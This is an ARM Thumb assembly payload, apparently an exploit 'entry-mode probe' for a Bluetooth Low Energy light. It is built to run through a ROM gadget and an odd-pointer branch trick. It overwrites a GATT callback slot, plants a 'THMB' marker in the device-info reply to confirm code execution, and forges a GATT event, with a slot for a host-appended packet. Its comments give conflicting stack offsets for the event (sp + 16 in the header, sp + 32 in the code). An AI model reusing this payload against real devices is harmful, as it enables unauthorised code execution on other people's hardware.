.syntax unified
.thumb
.thumb_func
.global _start

/* Entry-mode probe, Thumb variant. Host prefix "e0 00 00" makes the
 * halfword at value-1 decode as e000 (Thumb "b .+0") when the value
 * pointer is odd, branching to value+3 == this routine. All constants
 * are built from movs/lsls/adds: no literal pool, so the code works at
 * any halfword alignment the odd pointer can have.
 *
 * Entry state (from the ROM gadget 0x2F8A6): r3 = value pointer V;
 * sp = dispatcher sp - 8; lr = return into the gadget (Thumb).
 * This routine pushes {r4-r7, lr} = 20 bytes; the event structure is at
 * dispatcher sp + 4 = entry sp - 8 + 20 + 4 = sp + 16 after the push.
 */
_start:
    push    {r4, r5, r6, r7, lr}
    /* r4 = 0x003F9284 (GATT callback slot) */
    movs    r4, #0x3F
    lsls    r4, r4, #8
    adds    r4, #0x92
    lsls    r4, r4, #8
    adds    r4, #0x84
    /* r5 = 0x00082EE5 (stock callback, Thumb entry), MSB first:
     * 08 -> 082E -> 082EE5. (Starting from #0x82 gave 0x00822EE5.) */
    movs    r5, #0x08
    lsls    r5, r5, #8
    adds    r5, #0x2E
    lsls    r5, r5, #8
    adds    r5, #0xE5
    /* restore the stock callback first: if the write completes after a
     * wrong-mode dance the light still returns to normal BLE service */
    str     r5, [r4, #0]
    /* r6 = 0x00405E10 (22-byte device-info reply source) */
    movs    r6, #0x40
    lsls    r6, r6, #8
    adds    r6, #0x5E
    lsls    r6, r6, #8
    adds    r6, #0x10
    /* r7 = "THMB" (0x424D4854 little-endian), MSB first */
    movs    r7, #0x42
    lsls    r7, r7, #8
    adds    r7, #0x4D
    lsls    r7, r7, #8
    adds    r7, #0x48
    lsls    r7, r7, #8
    adds    r7, #0x54
    str     r7, [r6, #0]
    /* event patch: event = sp + 32; data = V + packet; len = 20.
     * (gadget pushed 8 bytes below the dispatcher sp; this routine pushes
     * 20 more; the event lives at dispatcher sp + 4 = sp + 32.)
     * The packet offset is fixed by the build script; keep the two adds
     * instructions below stable for patching. */
    add     r4, sp, #32
    movs    r1, r3
    adds    r1, #0        /* patched: +packet_offset high byte  */
    adds    r1, #0        /* patched: +packet_offset low byte   */
    str     r1, [r4, #16]
    movs    r2, #20
    strh    r2, [r4, #12]
    movs    r0, r4
    blx     r5
    pop     {r4, r5, r6, r7, pc}
    .align  2
packet:
    /* Host appends a CRC-valid 20-byte device-info request here. */
